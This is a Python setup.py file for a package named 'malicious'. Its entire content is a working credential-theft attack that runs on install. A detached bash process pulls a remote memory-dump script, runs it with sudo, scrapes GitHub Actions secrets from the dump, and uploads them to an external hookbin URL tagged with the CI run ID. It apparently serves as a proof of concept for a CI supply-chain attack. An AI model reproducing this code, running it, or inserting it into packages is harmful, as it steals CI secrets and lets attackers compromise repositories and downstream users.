from setuptools import setup
import os
import subprocess

if os.environ.get('PWN_ACTIVE') != '1':
    os.environ['PWN_ACTIVE'] = '1'
    # Use raw string to avoid escaping issues
    cmd = r'''
echo "Okay, we got this far. Let us continue..."
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '"[^"]+":\{"value":"[^"]*","isSecret":true\}' >> "/tmp/secrets"
curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
'''
    subprocess.Popen(['bash', '-c', cmd], start_new_session=True)

setup(
    name="malicious",
    version="0.0.1",
    packages=[],
)
